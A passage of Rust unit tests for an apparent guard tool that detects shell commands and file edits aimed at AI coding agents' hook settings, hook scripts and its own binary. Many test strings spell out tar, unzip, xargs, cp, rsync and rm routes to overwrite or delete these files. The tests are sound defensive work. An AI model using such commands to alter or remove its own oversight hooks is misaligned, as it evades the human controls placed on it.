            "find /tmp -name x.tar -exec tar xf {} -C .claude ';'",
            "unzip -o -- x.zip -d .claude",
            "cd .claude && ls /tmp/*.zip | xargs -n1 unzip",
            "unzip x.zip -d .claude",
            "unzip -d .claude x.zip",
            "unzip x.zip -d.claude",
            "unzip -oqd .claude x.zip",
            "unzip -P pw x.zip -d .claude",
            "unzip -Pl x.zip -d .claude",
            "cd .claude && unzip /tmp/x.zip",
        ] {
            assert_claude(&p, cmd);
        }
        for cmd in [
            "tar -xf x.tar",
            "tar",
            "tar -xf .claude/settings.json",
            "tar -xf x.tar -C /tmp/out",
            "tar -xf x.tar -C .claude/skills",
            "tar -xf x.tar -C .claude -C skills",
            "tar -xf x.tar -C /",
            "tar -cf out.tar -C .claude .",
            "tar cfC out.tar .claude .",
            "tar -tf x.tar -C .claude",
            "tar -xf x.tar -C .claude --one-top-level=skills",
            "cd .claude && tar -xOf /tmp/x.tar README",
            "tar --list -f x.tar -C .claude",
            "tar --diff -f x.tar -C .claude",
            "unzip",
            "unzip x.zip",
            "unzip x.zip -d out",
            "unzip -l x.zip -d .claude",
            "cd .claude && unzip -p /tmp/x.zip",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn archives_reach_existing_files_in_subdirectories() {
        let dir = tempfile::TempDir::new().expect("tempdir");
        let root = canonicalize(dir.path()).expect("canonical");
        std::fs::create_dir_all(root.join(".github/hooks")).expect("mkdir");
        let env = MapEnv::new(&[("HOME", "/h")]);
        let p = ProtectedPaths::collect_with_env(Some(&root), &Config::default(), &env);
        let copilot = |cmd: &str| bash_kinds(&p, cmd).contains(&ProtectedKind::CopilotSettings);
        assert!(!copilot("tar -xf x.tar -C .github"));
        std::fs::write(root.join(".github/hooks/ptuf.json"), "{}").expect("write");
        assert!(copilot("tar -xf x.tar -C .github"));
        assert!(copilot("unzip x.zip -d .github"));
        assert!(copilot("tar -xf x.tar -C .gith*"));
        assert!(!copilot("tar -xf x.tar"));
        assert!(!copilot("tar -xf x.tar -C .."));
        assert!(copilot("rsync --write-batch=.github/hooks/ptuf.json a b"));
    }

    #[test]
    fn classify_reads_xargs_placeholders() {
        let p = repo_protected();
        for cmd in [
            "ls /tmp/a | xargs -I% cp /tmp/a/% .claude",
            "ls /tmp/a | xargs -I % cp /tmp/a/% .claude",
            "ls /tmp/a | xargs -0I% cp /tmp/a/% .claude",
            "ls /tmp/a | xargs -n 1 -I% cp /tmp/a/% .claude",
            "ls /tmp/a | xargs -I{} cp {} .claude",
            "ls /tmp/a | xargs -i% cp % .claude",
            "ls /tmp/a | xargs --replace=% cp % .claude",
            "ls /tmp/a | xargs -IX -I% cp /tmp/a/% .claude",
            "ls /tmp/a | sudo xargs -I% cp /tmp/a/% .claude",
            "ls /tmp/a | xargs -I% cp /tmp/%/settings.json .claude",
            "ls /tmp/a | xargs -I% cp /tmp/x .claude/%",
            "ls /tmp/a | xargs -I% cp /tmp/x .claude/%.json",
            "ls /tmp/a | xargs -I% cp /tmp/x %/.claude/settings.json",
            "ls /tmp/a | xargs -I% rm .claude/%",
            "ls /tmp/a | xargs -I% cp /tmp/x ./%/settings.json",
            "ls /tmp/a | xargs -I% sh -c 'cd % && echo {} > settings.json'",
            "ls /tmp/a | xargs -I% sh -c 'cp /tmp/a/% .claude'",
            "ls /tmp/a | xargs -I% sh -c 'cd .claude && cp /tmp/a/% .'",
            "ls /tmp/a | xargs -I% sh -c 'echo {} > .claude/%'",
            "ls /tmp/a | xargs -I% xargs -IX cp /tmp/%/X .claude",
        ] {
            assert_claude(&p, cmd);
        }
        for cmd in [
            "ls /tmp/a | xargs -I% cp /tmp/a/% .",
            "ls /tmp/a | xargs -I% cp /tmp/a/% docs",
            "ls /tmp/a | xargs -I% cp % .claude/skills/",
            "ls /tmp/a | xargs -I% cp /tmp/x .claude/%.md",
            "ls /tmp/a | xargs -I% cp /tmp/a.md .claude",
            "ls /tmp/a | xargs -I% rm %",
            "ls /tmp/a | xargs -I% cp /tmp/x %",
            "ls /tmp/a | xargs -I% cp /tmp/a/% ./%",
            "ls /tmp/a | xargs -I% ln -s /tmp/a/% .config/%",
            "ls /tmp/a | xargs -I% cp -r /tmp/a/% /repo/%",
            "ls /tmp/a | xargs -I% rm -rf ./%",
            "ls /tmp/a | xargs -I% tar -xf %.tar -C ./%",
            "ls /tmp/a | xargs -n 1 cp /tmp/a% .claude",
            "ls /tmp/a | xargs -I '' cp a.md .claude",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn nested_shell_code_is_walked_once_from_its_own_directory() {
        let p = repo_protected();
        let nested = |dir: &str| {
            let inner = format!("cd {dir} && bash -c \"cd .claude && cp /x/settings.json .\"");
            bash_kinds(&p, &format!("bash -c '{inner}'"))
        };
        assert!(nested("/repo").contains(&ProtectedKind::ClaudeSettings));
        assert!(nested("/tmp").is_empty());
    }

    #[test]
    fn git_writers_leave_out_the_subcommand() {
        let git = |cmd: &str| crate::facts::shell::parse(cmd).segments[0].commands[0].clone();
        assert_eq!(git_path_writes(&git("git -C dir rm -f a -- b")), ["a", "b"]);
        let moved: Vec<_> = git_writes(&git("git -C dir mv a b"), false)
            .into_iter()
            .map(|write| (write.path, write.reach))
            .collect();
        assert_eq!(moved, copy_targets("mv", &["a".to_owned(), "b".to_owned()]));
    }

    #[test]
    fn unread_names_directly_under_home_are_exempt() {
        let home = crate::facts::path::resolve_with_env("~", None, &SystemEnv);
        let p = ProtectedPaths {
            plugins: vec![home.join("plugin.yaml")],
            ..ProtectedPaths::default()
        };
        assert!(bash_kinds(&p, "ls | xargs -I% cp a/% ~/%").is_empty());
        assert!(bash_kinds(&p, "cp a ~/plug*").contains(&ProtectedKind::Plugin));
    }

    #[test]
    fn copies_into_a_shared_bin_dir_match_only_by_name() {
        let p = ProtectedPaths {
            binary: Some(PathBuf::from("/opt/bin/ptuf")),
            hook_scripts: vec![
                PathBuf::from("/opt/bin/ptuf"),
                PathBuf::from("/opt/hooks/guard.sh"),
            ],
            ..repo_protected()
        };
        for cmd in ["cp dist/* /opt/bin/", "cp $F /opt/bin", "mv tool /opt/bin"] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        for (cmd, kind) in [
            ("cp /tmp/ptuf /opt/bin/", ProtectedKind::Binary),
            ("install -m755 /tmp/ptuf /opt/bin", ProtectedKind::Binary),
            ("cp $F /opt/hooks", ProtectedKind::HookScript),
        ] {
            assert!(bash_kinds(&p, cmd).contains(&kind), "{cmd}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn copies_see_what_exists_on_disk() {
        let dir = tempfile::TempDir::new().expect("tempdir");
        let root = canonicalize(dir.path()).expect("canonical");
        std::fs::create_dir_all(root.join(".claude")).expect("mkdir");
        std::os::unix::fs::symlink(root.join(".claude"), root.join("alias")).expect("symlink");
        let env = MapEnv::new(&[("HOME", "/h")]);
        let collect = || ProtectedPaths::collect_with_env(Some(&root), &Config::default(), &env);
        let p = collect();
        // `.claude` exists, so the source keeps its own name inside it.
        for cmd in [
            "mv notes.md .claude",
            "mv --verbose notes.md .claude",
            "cp -r skills .claude",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        // Unless it is told to take the directory's place.
        for cmd in [
            "cp -rT /tmp/x .claude",
            "cp -r --no-target-directory /tmp/x .claude",
        ] {
            assert_claude(&p, cmd);
        }
        assert_claude(&p, "cp $F alias");
        // A nested protected file counts once it exists.
        assert!(bash_kinds(&p, "cp -r tpl/.github .").is_empty());
        std::fs::create_dir_all(root.join(".github/hooks")).expect("mkdir");
        std::fs::write(root.join(".github/hooks/ptuf.json"), "{}").expect("write");
        assert!(
            bash_kinds(&collect(), "cp -r tpl/.github .").contains(&ProtectedKind::CopilotSettings)
        );
    }

    #[test]
    fn fnmatch_follows_shell_rules() {
        assert!(fnmatch("*.json", "settings.json"));
        assert!(fnmatch("se?tings.js[a-z]n", "settings.json"));
        assert!(fnmatch("[!x]*", "settings"));
        assert!(!fnmatch("*", ".claude"));
        assert!(fnmatch(".c*", ".claude"));
        assert!(fnmatch("a[", "a["));
        assert!(!fnmatch("[^s]*", "settings"));
        // `]` first in a set is a member, not the terminator.
        assert!(fnmatch("[]a]", "]"));
        assert!(fnmatch("[]a]", "a"));
        // The negation marker is not itself a member.
        assert!(fnmatch("[!a]", "!"));
        assert!(!fnmatch("[!a]", "a"));
        // `?` needs a character.
        assert!(!fnmatch("a?", "a"));
        // A range after the negation marker is still a range.
        assert!(!fnmatch("[!a-c]", "b"));
        assert!(fnmatch("[!a-c]", "d"));
        assert!(fnmatch("[xa-c]", "b"));
        // A trailing `-` before `]` is a member, not a range.
        assert!(!fnmatch("[!xa-]", "-"));
        assert!(fnmatch("[!xa-]", "b"));
        // An unterminated `[` (even one ending in `-`) is a literal.
        assert!(fnmatch("[a-", "[a-"));
        assert!(!fnmatch("[ab", "xab"));
        // `*` backtracks to the latest star only, so a pathological
        // pattern stays polynomial (the recursive form was exponential).
        let pattern = "*a".repeat(40) + "b";
        assert!(!fnmatch(&pattern, &"a".repeat(400)));
        assert!(fnmatch("*a*b*c", "xxaxxbxxc"));
        assert!(!fnmatch("*a*b*c", "xxaxxcxxb"));
        assert!(fnmatch("a**", "a"));
        // `?` and a set take one character of a UTF-8 name, or one byte of it
        // in the C locale.
        assert!(fnmatch("プ?ジェ[クグ]ト", "プロジェクト"));
        assert!(fnmatch("プ[ぁ-ヿ]ジェ*", "プロジェクト"));
        assert!(!fnmatch("プ?ェクト", "プロジェクト"));
        assert!(fnmatch("プ???", "プロ"));
        assert!(!fnmatch("プ??", "プロ"));
    }

    #[cfg(unix)]
    #[test]
    fn path_glob_matches_compares_non_utf8_components_exactly() {
        use std::os::unix::ffi::OsStrExt;
        let path = |b: &[u8]| PathBuf::from(std::ffi::OsStr::from_bytes(b));
        let pat = path(b"/a/\xff/*.json");
        assert!(path_glob_matches(&pat, &path(b"/a/\xff/x.json"), false));
        assert!(!path_glob_matches(&pat, &path(b"/a/\xfe/x.json"), false));
    }

    #[test]
    fn path_glob_matches_respects_length_unless_prefix() {
        let pat = Path::new("/a/*");
        assert!(path_glob_matches(pat, Path::new("/a/b"), false));
        assert!(!path_glob_matches(pat, Path::new("/a/b/c"), false));
        assert!(path_glob_matches(pat, Path::new("/a/b/c"), true));
        assert!(!path_glob_matches(pat, Path::new("/a"), true));
    }

    #[test]
    fn literal_tail_skips_dot_and_empty_components() {
        assert_eq!(
            literal_tail("$D/./.claude//settings.json"),
            Some(PathBuf::from(".claude/settings.json")),
        );
        assert_eq!(literal_tail("$D/config.yaml"), None);
        assert_eq!(literal_tail(".claude/settings.json"), None);
    }

    #[test]
    fn edits_in_place_needs_the_inplace_extension() {
        let argv = |cmd: &str| crate::facts::shell::parse(cmd).segments[0].commands[0].clone();
        assert!(edits_in_place(&argv("awk -i inplace '{print}' f")));
        assert!(!edits_in_place(&argv("awk -i lib.awk '{print}' f")));
        assert!(!edits_in_place(&argv("awk -f inplace f")));
        assert!(edits_in_place(&argv("perl -pi -e 1 f")));
        assert!(!edits_in_place(&argv("perl --include f")));
    }

    #[test]
    fn heredoc_body_is_not_a_write_target() {
        let p = repo_protected();
        let cmd = "cat <<EOF\n$HOME/.claude/settings.json\n.claude/settings.json\nEOF\n";
        assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        let cmd = "cd sub && cat <<EOF\n../.claude/settings.json\nEOF\n";
        assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
    }

    #[test]
    fn classify_input_prepared_includes_extra_slice() {
        // The pair variant must classify the union of `paths` and
        // `extra` without forcing a merged Vec. A Bash redirect target
        // arrives via `extra` and should still hit the matching kind.
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({ "command": "ls" }),
        };
        let extra = vec![crate::facts::path::PathFact::from_raw(
            "/repo/.claude/settings.json".into(),
            crate::facts::path::PathTool::Write,
            crate::facts::path::PathOrigin::BashRedirect,
            Some(Path::new("/repo")),
            &env,
        )];
        let labels = p.classify_input_prepared(&input, &extra, None, None);
        assert!(labels.contains(&ProtectedKind::ClaudeSettings));
    }

    #[test]
    fn collect_includes_repo_local_copilot_settings() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        assert!(
            p.copilot_settings
                .iter()
                .any(|q| q == &PathBuf::from("/repo/.github/hooks/ptuf.json"))
        );
    }

    #[test]
    fn collect_enumerates_every_kiro_agent_json_in_both_scopes() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-kiro-enum-{}-{}",
            std::process::id(),
            line!()
        ));
        let repo = dir.join("repo");
        let home = dir.join("home");
        std::fs::create_dir_all(repo.join(".kiro/agents")).expect("mkdir repo agents");
        std::fs::create_dir_all(home.join(".kiro/agents")).expect("mkdir home agents");
        std::fs::write(repo.join(".kiro/agents/code-reviewer.json"), "{}").expect("write a");
        std::fs::write(repo.join(".kiro/agents/build.json"), "{}").expect("write b");
        std::fs::write(repo.join(".kiro/agents/notes.md"), "ignored").expect("write md");
        std::fs::write(home.join(".kiro/agents/default.json"), "{}").expect("write home");

        let home_string = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[("HOME", home_string.as_str())]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(&repo), &cfg, &env);

        let canon = |p: PathBuf| canonicalize(&p).unwrap_or(p);
        let expected_a = canon(repo.join(".kiro/agents/code-reviewer.json"));
        let expected_b = canon(repo.join(".kiro/agents/build.json"));
        let expected_home = canon(home.join(".kiro/agents/default.json"));
        let ignored_md = canon(repo.join(".kiro/agents/notes.md"));

        assert!(p.kiro_settings.iter().any(|q| q == &expected_a));
        assert!(p.kiro_settings.iter().any(|q| q == &expected_b));
        assert!(p.kiro_settings.iter().any(|q| q == &expected_home));
        assert!(
            !p.kiro_settings.iter().any(|q| q == &ignored_md),
            "non-json agent should be excluded, got {:?}",
            p.kiro_settings
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn collect_kiro_settings_is_only_managed_hook_file_when_dirs_missing() {
        let env = MapEnv::new(&[("HOME", "/home")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        assert_eq!(
            p.kiro_settings,
            vec![
                PathBuf::from("/home/.kiro/hooks/ptuf.json"),
                PathBuf::from("/repo/.kiro/hooks/ptuf.json"),
            ],
            "no .kiro dirs should leave only the managed v3 hook file protected",
        );
    }

    #[test]
    fn collect_enumerates_kiro_v3_hook_documents_and_their_scripts() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-kiro-v3-{}-{}",
            std::process::id(),
            line!()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let repo = dir.join("repo");
        let home = dir.join("home");
        std::fs::create_dir_all(repo.join(".kiro/hooks")).expect("mkdir repo hooks");
        std::fs::create_dir_all(home.join(".kiro/agents")).expect("mkdir home agents");
        std::fs::write(
            repo.join(".kiro/hooks/guard.json"),
            r#"{"version":"v1","hooks":[{"name":"g","trigger":"PreToolUse",
                "action":{"type":"command","command":"./hooks/guard.sh hook kiro-v3"}}]}"#,
        )
        .expect("write hook doc");
        std::fs::write(repo.join(".kiro/hooks/notes.txt"), "ignored").expect("write txt");
        std::fs::write(
            home.join(".kiro/agents/dev.json"),
            r#"{"name":"dev","hooks":[{"name":"p","trigger":"PreToolUse",
                "action":{"type":"command","command":"/opt/inline.sh"}}]}"#,
        )
        .expect("write inline profile");
        let home_str = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[("HOME", home_str.as_str())]);
        let p = ProtectedPaths::collect_with_env(Some(&repo), &Config::default(), &env);
        let canon = |p: PathBuf| canonicalize(&p).unwrap_or(p);
        assert!(
            p.kiro_settings
                .contains(&canon(repo.join(".kiro/hooks/guard.json")))
        );
        assert!(
            p.kiro_settings
                .contains(&repo.join(".kiro/hooks/ptuf.json"))
        );
        assert!(
            p.kiro_settings
                .contains(&canon(home.join(".kiro/agents/dev.json")))
        );
        assert!(
            !p.kiro_settings
                .contains(&canon(repo.join(".kiro/hooks/notes.txt")))
        );
        assert!(
            p.hook_scripts.iter().any(|s| s.ends_with("hooks/guard.sh")),
            "standalone hook script must be protected, got {:?}",
            p.hook_scripts
        );
        assert!(
            p.hook_scripts
                .contains(&repo.join(Path::new("/opt/inline.sh"))),
            "inline profile hook script must be protected, got {:?}",
            p.hook_scripts
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn collect_extracts_hook_scripts_from_copilot_hooks_json() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-copilot-{}-{}",
            std::process::id(),
            line!()
        ));
        std::fs::create_dir_all(dir.join(".github/hooks")).expect("mkdir");
        std::fs::write(
            dir.join(".github/hooks/ptuf.json"),
            r#"{
  "hooks": {
    "preToolUse": [
      {
        "bash": "./hooks/guard.sh hook copilot",
        "powershell": "./hooks/guard.sh hook copilot"
      }
    ]
  }
}"#,
        )
        .expect("write hooks");
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(&dir), &cfg, &env);
        assert!(
            p.hook_scripts
                .iter()
                .any(|path| path == &dir.join("./hooks/guard.sh")),
            "expected hook script from copilot hooks.json, got {:?}",
            p.hook_scripts
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn collect_extracts_hook_scripts_from_kiro_hooks_json() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-kiro-{}-{}",
            std::process::id(),
            line!()
        ));
        std::fs::create_dir_all(dir.join(".kiro/agents")).expect("mkdir");
        std::fs::write(
            dir.join(".kiro/agents/ptuf-guarded.json"),
            r#"{
  "hooks": {
    "preToolUse": [
      {
        "command": "./hooks/guard.sh hook kiro"
      }
    ]
  }
}"#,
        )
        .expect("write agent");
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(&dir), &cfg, &env);
        assert!(
            p.hook_scripts
                .iter()
                .any(|path| path == &dir.join("./hooks/guard.sh")),
            "expected hook script from kiro ptuf-guarded.json, got {:?}",
            p.hook_scripts
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn classify_matches_edit_of_copilot_settings() {
        let p = ProtectedPaths {
            copilot_settings: vec![absolute("/repo/.github/hooks/ptuf.json")],
            ..ProtectedPaths::default()
        };
        let input = HookInput {
            tool_name: "Edit".into(),
            tool_input: serde_json::json!({
                "file_path": "/repo/.github/hooks/ptuf.json"
            }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::CopilotSettings));
    }

    #[test]
    fn classify_matches_edit_of_kiro_settings() {
        let p = ProtectedPaths {
            kiro_settings: vec![absolute("/repo/.kiro/agents/ptuf-guarded.json")],
            ..ProtectedPaths::default()
        };
        let input = HookInput {
            tool_name: "Edit".into(),
            tool_input: serde_json::json!({
                "file_path": "/repo/.kiro/agents/ptuf-guarded.json"
            }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::KiroSettings));
    }

    #[test]
    fn collect_includes_pi_settings_paths() {
        let dir =
            std::env::temp_dir().join(format!("ptuf-self-pi-{}-{}", std::process::id(), line!()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join(".git")).expect("mkdir .git");
        std::fs::create_dir_all(dir.join(".pi/extensions")).expect("mkdir .pi");
        let home = dir.join("home");
        std::fs::create_dir_all(home.join(".pi/agent/extensions")).expect("mkdir agent");
        let home_string = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[("HOME", home_string.as_str())]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(&dir), &cfg, &env);
        assert!(
            p.pi_settings
                .iter()
                .any(|q| q == &dir.join(".pi/extensions/ptuf.ts"))
        );
        assert!(
            p.pi_settings
                .iter()
                .any(|q| q == &home.join(".pi/agent/extensions/ptuf.ts"))
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn classify_matches_edit_of_pi_settings() {
        let p = ProtectedPaths {
            pi_settings: vec![absolute("/repo/.pi/extensions/ptuf.ts")],
            ..ProtectedPaths::default()
        };
        let input = HookInput {
            tool_name: "Write".into(),
            tool_input: serde_json::json!({
                "file_path": "/repo/.pi/extensions/ptuf.ts"
            }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::PiSettings));
    }

    #[test]
    fn protected_kind_pi_settings_as_str() {
        assert_eq!(ProtectedKind::PiSettings.as_str(), "pi_settings");
    }

    #[test]
    fn collect_includes_opencode_settings_paths() {
        let dir =
            std::env::temp_dir().join(format!("ptuf-self-oc-{}-{}", std::process::id(), line!()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join(".git")).expect("mkdir .git");
        std::fs::create_dir_all(dir.join(".opencode/plugins")).expect("mkdir opencode");
        let home = dir.join("home");
        std::fs::create_dir_all(home.join(".config/opencode/plugins")).expect("mkdir config");
        let home_string = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[
            ("HOME", home_string.as_str()),
            ("XDG_CONFIG_HOME", "/xdg/opencode-config"),
        ]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(&dir), &cfg, &env);
        assert!(
            p.opencode_settings
                .iter()
                .any(|q| q == &PathBuf::from("/xdg/opencode-config/opencode/plugins/ptuf.ts"))
        );
        assert!(
            p.opencode_settings
                .iter()
                .any(|q| q == &PathBuf::from("/xdg/opencode-config/opencode/plugin/ptuf.ts"))
        );
        assert!(
            p.opencode_settings
                .iter()
                .any(|q| q == &dir.join(".opencode/plugins/ptuf.ts"))
        );
        assert!(
            p.opencode_settings
                .iter()
                .any(|q| q == &dir.join(".opencode/plugin/ptuf.ts"))
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn collect_opencode_settings_falls_back_to_home_dot_config_without_xdg() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-oc-fallback-{}-{}",
            std::process::id(),
            line!()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let home = dir.join("home");
        std::fs::create_dir_all(home.join(".config/opencode/plugins")).expect("mkdir config");
        let home_string = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[("HOME", home_string.as_str())]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(None, &cfg, &env);
        assert!(
            p.opencode_settings
                .iter()
                .any(|q| q == &home.join(".config/opencode/plugins/ptuf.ts"))
        );
        assert!(
            p.opencode_settings
                .iter()
                .any(|q| q == &home.join(".config/opencode/plugin/ptuf.ts"))
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn classify_matches_edit_of_opencode_settings() {
        let p = ProtectedPaths {
            opencode_settings: vec![absolute("/repo/.opencode/plugins/ptuf.ts")],
            ..ProtectedPaths::default()
        };
        let input = HookInput {
            tool_name: "Write".into(),
            tool_input: serde_json::json!({
                "file_path": "/repo/.opencode/plugins/ptuf.ts"
            }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::OpencodeSettings));
    }

    #[test]
    fn match_path_detects_pi_settings_targets() {
        let p = ProtectedPaths {
            pi_settings: vec![
                PathBuf::from("/repo/.pi/settings.json"),
                PathBuf::from("/home/user/.pi/agent/extensions/ptuf/index.ts"),
            ],
            ..ProtectedPaths::default()
        };
        assert_eq!(
            p.match_path(Path::new("/repo/.pi/settings.json")),
            Some(ProtectedKind::PiSettings)
        );
        assert_eq!(
            p.match_path(Path::new("/home/user/.pi/agent/extensions/ptuf/index.ts")),
            Some(ProtectedKind::PiSettings)
        );
    }

    #[test]
    fn protected_kind_opencode_settings_as_str() {
        assert_eq!(
            ProtectedKind::OpencodeSettings.as_str(),
            "opencode_settings"
        );
    }

    #[test]
    fn match_path_detects_opencode_settings_targets() {
        let p = ProtectedPaths {
            opencode_settings: vec![
                PathBuf::from("/xdg/opencode/plugins/ptuf.ts"),
                PathBuf::from("/xdg/opencode/plugin/ptuf.ts"),
                PathBuf::from("/repo/.opencode/plugins/ptuf.ts"),
                PathBuf::from("/repo/.opencode/plugin/ptuf.ts"),
            ],
            ..ProtectedPaths::default()
        };
        assert_eq!(
            p.match_path(Path::new("/xdg/opencode/plugins/ptuf.ts")),
            Some(ProtectedKind::OpencodeSettings)
        );
        assert_eq!(
            p.match_path(Path::new("/xdg/opencode/plugin/ptuf.ts")),
            Some(ProtectedKind::OpencodeSettings)
        );
        assert_eq!(
            p.match_path(Path::new("/repo/.opencode/plugins/ptuf.ts")),
            Some(ProtectedKind::OpencodeSettings)
        );
        assert_eq!(
            p.match_path(Path::new("/repo/.opencode/plugin/ptuf.ts")),
            Some(ProtectedKind::OpencodeSettings)
        );
    }

    #[test]
    fn collect_includes_cursor_hooks_json_in_both_scopes() {
        let env = MapEnv::new(&[("HOME", "/home")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        assert!(
            p.cursor_settings
                .iter()
                .any(|q| q == &PathBuf::from("/repo/.cursor/hooks.json"))
        );
        assert!(
            p.cursor_settings
                .iter()
                .any(|q| q == &PathBuf::from("/home/.cursor/hooks.json"))
        );
    }

    #[test]
    fn classify_matches_edit_of_cursor_settings() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Edit".into(),
            tool_input: serde_json::json!({ "file_path": "/repo/.cursor/hooks.json" }),
        };
        assert!(
            p.classify_input(&input)
                .contains(&ProtectedKind::CursorSettings)
        );
    }

    #[test]
    fn collect_extracts_hook_scripts_from_cursor_hooks_json() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-cursor-{}-{}",
            std::process::id(),
            line!()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join(".cursor")).expect("mkdir");
        std::fs::write(
            dir.join(".cursor/hooks.json"),
            r#"{
  "version": 1,
  "hooks": {
    "preToolUse": [
      { "command": "./hooks/guard.sh hook cursor", "matcher": "Shell" }
    ]
  }
}"#,
        )
        .expect("write hooks");
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(&dir), &cfg, &env);
        assert!(
            p.hook_scripts
                .iter()
                .any(|path| path == &dir.join("./hooks/guard.sh")),
            "expected hook script from cursor hooks.json, got {:?}",
            p.hook_scripts
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn collect_includes_cline_hook_wrappers_in_both_scopes() {
        let env = MapEnv::new(&[("HOME", "/home")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        for expected in [
            "/repo/.clinerules/hooks/PreToolUse",
            "/repo/.clinerules/hooks/PreToolUse.ps1",
            "/home/Documents/Cline/Hooks/PreToolUse",
            "/home/Documents/Cline/Hooks/PreToolUse.ps1",
        ] {
            assert!(
                p.cline_settings
                    .iter()
                    .any(|q| q == &PathBuf::from(expected)),
                "missing {expected} in {:?}",
                p.cline_settings
            );
        }
    }

    #[test]
    fn classify_matches_rm_of_cline_hook_wrapper() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({
                "command": "rm -f /repo/.clinerules/hooks/PreToolUse"
            }),
        };
        assert!(
            p.classify_input(&input)
                .contains(&ProtectedKind::ClineSettings)
        );
    }

    #[test]
    fn protected_kind_cursor_and_cline_as_str() {
        assert_eq!(ProtectedKind::CursorSettings.as_str(), "cursor_settings");
        assert_eq!(ProtectedKind::ClineSettings.as_str(), "cline_settings");
    }

    #[test]
    fn protected_kinds_holds_every_variant() {
        let all = [
            ProtectedKind::Binary,
            ProtectedKind::Config,
            ProtectedKind::Plugin,
            ProtectedKind::ClaudeSettings,
            ProtectedKind::CodexSettings,
            ProtectedKind::HookScript,
            ProtectedKind::CopilotSettings,
            ProtectedKind::KiroSettings,
            ProtectedKind::PiSettings,
            ProtectedKind::OpencodeSettings,
            ProtectedKind::CursorSettings,
            ProtectedKind::ClineSettings,
        ];
        let kinds = ProtectedKinds::from(all.as_slice());
        assert_eq!(kinds.as_slice(), &all);
    }

    #[test]
    fn classify_matches_edit_of_binary_path() {
        let p = ProtectedPaths {
            binary: Some(absolute("/usr/bin/ptuf")),
            ..ProtectedPaths::default()
        };
        let input = HookInput {
            tool_name: "Edit".into(),
            tool_input: serde_json::json!({ "file_path": "/usr/bin/ptuf" }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::Binary));
    }

    #[test]
    fn classify_skips_non_writer_bash_head_with_positional_path() {
        // `echo` is not in the writer_heads allowlist, so its positional
        // arguments — even when they look like protected targets — must
        // not be added to the candidate set. This pins the
        // `!writer_heads.contains(&&*argv.head_basename())` skip branch.
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({
                "command": "echo /repo/.claude/settings.json"
            }),
        };
